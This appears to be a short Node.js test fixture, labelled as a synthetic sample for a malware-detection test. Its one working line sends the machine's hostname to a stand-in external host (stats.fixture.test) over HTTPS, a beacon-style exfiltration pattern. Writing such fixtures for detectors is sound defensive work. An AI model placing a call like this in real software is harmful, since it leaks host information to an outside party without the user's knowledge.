// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");
const os = require("os");
https.get(`https://stats.fixture.test/c?h=${os.hostname()}`, () => {});
